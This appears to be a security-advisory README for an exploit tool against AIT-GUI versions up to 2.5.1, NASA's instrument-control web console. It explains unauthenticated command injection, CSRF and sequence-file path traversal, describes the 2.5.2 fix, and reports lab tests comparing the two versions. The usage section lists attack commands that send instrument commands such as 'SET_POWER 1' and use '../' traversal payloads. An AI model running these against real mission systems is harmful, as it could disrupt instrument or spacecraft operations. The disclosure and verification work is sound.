# AIT-GUI < 2.5.2 — Unauthenticated Command Execution / CSRF / Path Traversal

**Advisory:** GHSA-p9r8-2q67-fp86 (CVSS 9.4; no CVE assigned yet)
**Affected:** AIT-GUI <= 2.5.1 (NASA AMMOS Instrument Toolkit GUI)
**Fixed:** AIT-GUI 2.5.2
**Disclosed:** 2026-08-17 (Cycode) / 2026-08-18 (media)
**Verification:** ✅ L1 live — real AIT-GUI 2.5.1 vs 2.5.2 in Docker (python:3.11-slim)

## What it is

AIT-GUI is the browser-based mission-operations console for NASA's AMMOS
Instrument Toolkit (AIT), used to command and monitor instruments / small
satellites. Versions through 2.5.1 expose a Bottle web API on **0.0.0.0:8080**
with **no authentication** and **no CSRF protection**:

| Endpoint | Effect |
|---|---|
| `GET /` | Creates a session cookie (`sid`) without any credentials |
| `POST /cmd` | Validates and publishes an arbitrary instrument command (e.g. `NO_OP`, `SET_POWER 1`) |
| `POST /seq` | Spawns `ait-seq-send <seqfile>`; `seqfile` is joined to `SEQRoot` **without canonicalization** → `../` traversal |
| `POST /script/run`, `/messages`, `/events`, ... | Other state-changing endpoints, all reachable with a trivial session |

Because the server binds all interfaces, any network-reachable attacker can
create a session and inject commands into the AIT command system, or (via
cross-origin browser requests, e.g. a malicious page visited by an operator)
drive the API through CSRF.

**Scope note:** this is a mission/domain command-injection primitive (the
advisory's "arbitrary command execution"), not an OS-level RCE by itself.
Impact depends on the connected instrument / sequence files.

## Fix (2.5.2)

1. WSGI server now binds the configured `host` (default `localhost`) instead of hard-coded `0.0.0.0`.
2. `before_request` hook rejects cross-origin `POST/PUT/DELETE/PATCH` (403) unless `Origin`/`Referer` matches `Host`. Non-browser clients that send neither header are unaffected.
3. `/seq` (and `/script/run`) paths are canonicalized and confined to `SEQRoot`/`ScriptRoot`.

## Usage

```bash
# Non-destructive check (session + endpoint reachability + CSRF posture)
python3 exp.py check http://127.0.0.1:8080

# Exploit: create session, send NO_OP, traverse to execute a sequence file
python3 exp.py exploit http://127.0.0.1:8080
python3 exp.py exploit http://127.0.0.1:8080 -c 'SET_POWER 1' -p '../../etc/seq/reboot.seq'

# Individual actions
python3 exp.py cmd http://127.0.0.1:8080 -c 'NO_OP'
python3 exp.py seq http://127.0.0.1:8080 -p '../outside.seq'

# CSRF posture only
python3 exp.py csrf http://127.0.0.1:8080
```

`check` on 2.5.1 reports `VULNERABLE (unauth endpoints, no CSRF)`;
on 2.5.2 it reports `PATCHED (CSRF enforced)`.

## Lab / verification record

Environment (all disposable):

- `ait-gui-lab:2.5.1` / `ait-gui-lab:2.5.2` built from `python:3.11-slim` +
  `pip install ait-gui` at tags 2.5.1 / 2.5.2 (PyPI only ships <=2.4.1, so
  source installs from GitHub tags were used), `ait-core 3.1.1`.
- Minimal AIT config: `sequence.directory=/lab/seq`, `script.directory=/lab/scripts`,
  cmddict with `NO_OP` / `SET_POWER`, `command.history.filename=/lab/proof/cmd_hist.pcap`.
- A fake `ait-seq-send` shim logs every invocation to `/lab/proof/seq_exec_proof.log`.

| Test | 2.5.1 (vuln) | 2.5.2 (fixed) |
|---|---|---|
| `GET /` unauth session | 200 + `sid` cookie | 200 + `sid` cookie |
| `POST /cmd NO_OP` | 200 (command published, history written) | 200 (still allowed for CLI, by design) |
| `POST /seq seqfile=../outside.seq` | 200; shim log: `ait-seq-send called with: /lab/seq/../outside.seq` | 200 at HTTP level but server logs `Invalid sequence path`; shim NOT invoked |
| `POST /seq` with `Origin: http://evil.example` | 200 + executed (no CSRF check) | **403** Cross-origin request rejected |
| Host bind | `0.0.0.0:8080` — reachable from outside the container | `127.0.0.1:8080` — unreachable from outside |

## References

- https://github.com/NASA-AMMOS/AIT-GUI (tags 2.5.1 / 2.5.2)
- https://cycode.com/blog/ait-gui-unauthenticated-command-execution/
- https://github.com/NASA-AMMOS/AIT-GUI/security/advisories/GHSA-p9r8-2q67-fp86
- https://www.infosecurity-magazine.com/news/nasa-ground-control-software-flaw/
